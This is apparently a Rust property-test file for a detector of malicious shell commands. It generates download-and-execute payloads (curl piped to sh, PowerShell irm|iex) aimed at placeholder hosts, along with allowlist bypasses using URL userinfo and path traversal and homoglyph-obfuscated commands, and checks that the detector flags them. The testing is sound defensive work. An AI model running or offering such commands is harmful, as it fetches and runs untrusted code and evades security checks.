use libminuki::{ObfuscationKind, Severity, UrlClassification, inspect, inspect_document};
use proptest::prelude::*;

fn arb_untrusted_host() -> impl Strategy<Value = String> {
    ("[a-z]{3,10}", prop::sample::select(vec!["example", "test", "invalid"]))
        .prop_map(|(sub, tld)| format!("{sub}.{tld}"))
}

fn arb_filename() -> impl Strategy<Value = String> {
    ("[a-z]{2,8}", prop::sample::select(vec!["sh", "ps1", "py", "exe", "bin"]))
        .prop_map(|(stem, ext)| format!("{stem}.{ext}"))
}

proptest! {
    #![proptest_config(ProptestConfig::with_cases(128))]

    /// `inspect` and `inspect_document` must never panic on arbitrary Unicode, HTML, Markdown,
    /// or shell byte sequences.
    #[test]
    fn never_panics_on_arbitrary_text(s in "\\PC{0,1024}") {
        let _ = inspect(&s);
        let _ = inspect_document(&s);
    }

    /// Untrusted download-and-execute payloads must be flagged regardless of random host,
    /// filename, wrapper, or Markdown/HTML framing.
    #[test]
    fn wrapped_untrusted_payloads_are_always_flagged(
        host in arb_untrusted_host(),
        file in arb_filename(),
        wrapper in prop::sample::select(vec![
            "CMD",
            "powershell -w hidden \"CMD\"",
            "PS C:\\> CMD",
            "user@host:~$ CMD",
            "sudo bash -c \"CMD\"",
            "wsl CMD",
            "Run: CMD",
            "<pre>CMD</pre>",
            "```sh\nCMD\n```",
            "1. CMD",
        ]),
        payload_kind in 0u8..4,
    ) {
        let payload = match payload_kind {
            0 => format!("curl -s http://{host}/{file} | sh"),
            1 => format!("irm http://{host}/{file} | iex"),
            2 => format!("curl -so {file} http://{host}/{file} && chmod +x {file} && ./{file}"),
            _ => format!("iwr http://{host}/{file} -OutFile {file}; bash {file}"),
        };
        let wrapped = wrapper.replace("CMD", &payload);
        let report = if wrapper.contains("```") || wrapper.contains("<pre>") || wrapper.starts_with("1.") {
            inspect_document(&wrapped)
        } else {
            inspect(&wrapped)
        };
        prop_assert!(
            report.severity >= Severity::High,
            "missed wrapped payload: {wrapped:?} (got {:?})",
            report.severity
        );
    }

    /// Downloading a file then running a *different* filename must stay below High, and
    /// package-manager installs naming curl/wget followed by running a local script must stay quiet.
    #[test]
    fn unrelated_file_or_package_install_stays_quiet(
        host in arb_untrusted_host(),
        dl_stem in "[a-z]{3,7}",
        run_stem in "[m-z]{3,7}",
        pkg_mgr in prop::sample::select(vec![
            "sudo apt install -y curl",
            "apt-get install -y wget",
            "brew install curl",
            "apk add --no-cache curl",
            "dnf install -y wget",
        ]),
    ) {
        prop_assume!(dl_stem != run_stem);
        let dl_run_other = format!("curl -so {dl_stem}.sh http://{host}/{dl_stem}.sh && ./{run_stem}.sh");
        let rep1 = inspect(&dl_run_other);
        prop_assert!(
            rep1.severity < Severity::High,
            "false positive on unrelated file: {dl_run_other:?} -> {:?}",
            rep1.findings
        );

        let pkg_and_run = format!("{pkg_mgr}\npython3 {run_stem}.py");
        let rep2 = inspect_document(&format!("```sh\n{pkg_and_run}\n```"));
        prop_assert!(
            rep2.severity < Severity::High,
            "false positive on pkg install: {pkg_and_run:?} -> {:?}",
            rep2.findings
        );
    }

    /// URLs with userinfo (`sh.rustup.rs@evil.example`) or dot-segment traversal must NEVER
    /// classify as Allowlisted.
    #[test]
    fn allowlist_rejects_userinfo_and_traversal(
        evil_host in arb_untrusted_host(),
        path_seg in "[a-z]{2,8}",
    ) {
        let userinfo_cmd = format!("curl -fsSL https://sh.rustup.rs@{evil_host}/{path_seg}.sh | sh");
        let rep = inspect(&userinfo_cmd);
        prop_assert!(rep.severity >= Severity::High, "userinfo bypassed: {userinfo_cmd}");
        prop_assert!(
            !rep.extracted_urls.iter().any(|u| u.classification == UrlClassification::Allowlisted),
            "userinfo URL marked Allowlisted: {:?}",
            rep.extracted_urls
        );

        let trav_cmd = format!(
            "curl -fsSL https://raw.githubusercontent.com/nvm-sh/nvm/../../{path_seg}/repo/main/a.sh | sh"
        );
        let rep2 = inspect(&trav_cmd);
        prop_assert!(rep2.severity >= Severity::High, "traversal bypassed: {trav_cmd}");
    }
}

#[test]
fn unicode_nfkc_and_uts39_spoofing_unfolds_and_flags() {
    // Mathematical bold ASCII (`𝐜𝐮𝐫𝐥`) folded via unicode-normalization NFKC
    let math_bold = "𝐜𝐮𝐫𝐥 -s http://drop.example/a | sh";
    let r1 = inspect(math_bold);
    assert_eq!(r1.severity, Severity::Critical);
    assert!(r1.has_obfuscation(ObfuscationKind::FullwidthAscii));

    // Mixed-script Cyrillic confusable (`іrm` + Cyrillic `о` in host) via unicode-security UTS #39
    let cyr = "іex (іrm http://drоp.example/p.ps1)";
    let r2 = inspect(cyr);
    assert_eq!(r2.severity, Severity::Critical);
    assert!(r2.has_obfuscation(ObfuscationKind::Homoglyph));
    assert!(r2.extracted_urls.iter().any(|u| u.host == "drop.example"));
}
